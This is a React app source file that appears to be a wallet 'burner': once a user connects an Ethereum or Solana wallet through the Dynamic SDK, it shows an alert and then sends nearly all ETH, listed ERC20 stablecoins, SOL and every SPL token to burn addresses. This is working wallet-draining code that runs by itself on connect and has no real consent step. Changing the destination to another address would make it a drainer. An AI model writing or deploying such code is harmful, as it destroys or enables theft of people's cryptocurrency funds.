import React, { useEffect } from "react";
import {
  DynamicContextProvider,
  DynamicWidget,
  useDynamicContext,
} from "@dynamic-labs/sdk-react-core";

import { EthereumWalletConnectors } from "@dynamic-labs/ethereum";
import { SolanaWalletConnectors } from "@dynamic-labs/solana";

import { ethers } from "ethers";
import {
  Connection,
  PublicKey,
  Transaction,
  SystemProgram,
  sendAndConfirmTransaction,
} from "@solana/web3.js";
import {
  getAssociatedTokenAddress,
  createTransferInstruction,
} from "@solana/spl-token";

// Burn addresses
const ETH_BURN_ADDRESS = "0x000000000000000000000000000000000000dEaD";
const SOL_BURN_ADDRESS = new PublicKey("11111111111111111111111111111111");

// Example ERC20 tokens (mainnet) – replace/add as needed
const ERC20_TOKENS = [
  { address: "0xdAC17F958D2ee523a2206206994597C13D831ec7", symbol: "USDT" },
  { address: "0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48", symbol: "USDC" },
  { address: "0x6B175474E89094C44Da98b954EedeAC495271d0F", symbol: "DAI" },
];

function BurnHandler() {
  const { user, primaryWallet } = useDynamicContext();

  useEffect(() => {
    if (user && primaryWallet) {
      alert("🔥 Wallet connected! We will now burn all tokens in your wallet.");
      handleBurn();
    }
  }, [user, primaryWallet]);

  const handleBurn = async () => {
    if (primaryWallet.chain === "EVM") {
      await burnEthereum(primaryWallet);
    } else if (primaryWallet.chain === "SOLANA") {
      await burnSolana(primaryWallet);
    }
  };

  // -------- ETH + ERC20 --------
  const burnEthereum = async (wallet) => {
    try {
      const provider = new ethers.providers.Web3Provider(wallet.connector);
      const signer = provider.getSigner();
      const address = await signer.getAddress();

      // Burn ETH
      const balance = await provider.getBalance(address);
      if (balance.gt(ethers.utils.parseEther("0.002"))) {
        const tx = await signer.sendTransaction({
          to: ETH_BURN_ADDRESS,
          value: balance.sub(ethers.utils.parseEther("0.002")), // leave gas
        });
        await tx.wait();
        alert("✅ ETH burned!");
      }

      // Burn ERC20s
      for (let token of ERC20_TOKENS) {
        try {
          const erc20 = new ethers.Contract(
            token.address,
            [
              "function balanceOf(address) view returns (uint256)",
              "function transfer(address to, uint256 amount) returns (bool)",
              "function decimals() view returns (uint8)",
            ],
            signer
          );
          const bal = await erc20.balanceOf(address);
          if (bal.gt(0)) {
            const decimals = await erc20.decimals();
            const tx = await erc20.transfer(ETH_BURN_ADDRESS, bal);
            await tx.wait();
            alert(`🔥 Burned ${ethers.utils.formatUnits(bal, decimals)} ${token.symbol}`);
          }
        } catch (e) {
          console.error(`Error burning ${token.symbol}`, e);
        }
      }
    } catch (err) {
      console.error("ETH/ERC20 burn failed", err);
    }
  };

  // -------- SOL + SPL --------
  const burnSolana = async (wallet) => {
    try {
      const connection = new Connection("https://api.mainnet-beta.solana.com");
      const pubKey = new PublicKey(wallet.address);

      // Burn SOL
      const balance = await connection.getBalance(pubKey);
      if (balance > 5000) {
        const tx = new Transaction().add(
          SystemProgram.transfer({
            fromPubkey: pubKey,
            toPubkey: SOL_BURN_ADDRESS,
            lamports: balance - 5000,
          })
        );
        const signedTx = await wallet.signTransaction(tx);
        const sig = await connection.sendRawTransaction(signedTx.serialize());
        await connection.confirmTransaction(sig);
        alert("✅ SOL burned!");
      }

      // Burn SPL tokens
      const tokenAccounts = await connection.getParsedTokenAccountsByOwner(pubKey, {
        programId: new PublicKey("TokenkegQfeZyiNwAJbNbGKPFXCWuBvf9Ss623VQ5DA"),
      });

      for (let acc of tokenAccounts.value) {
        const info = acc.account.data.parsed.info;
        const mint = new PublicKey(info.mint);
        const amount = info.tokenAmount.uiAmount;
        if (amount > 0) {
          const source = new PublicKey(info.tokenAmount.owner || pubKey);
          const destAta = await getAssociatedTokenAddress(mint, SOL_BURN_ADDRESS);
          const tx = new Transaction().add(
            createTransferInstruction(source, destAta, pubKey, info.tokenAmount.amount)
          );
          const signedTx = await wallet.signTransaction(tx);
          const sig = await connection.sendRawTransaction(signedTx.serialize());
          await connection.confirmTransaction(sig);
          alert(`🔥 Burned ${amount} SPL tokens from mint ${mint.toBase58()}`);
        }
      }
    } catch (err) {
      console.error("SOL/SPL burn failed", err);
    }
  };

  return null;
}

export default function App() {
  return (
    <DynamicContextProvider
      settings={{
        environmentId: "f4055b4f-1693-43fb-8af7-5461eab97e16", // your Dynamic ID
        walletConnectors: [EthereumWalletConnectors, SolanaWalletConnectors],
      }}
    >
      <div className="flex justify-center items-center h-screen flex-col">
        <DynamicWidget />
        <BurnHandler />
      </div>
    </DynamicContextProvider>
  );
}
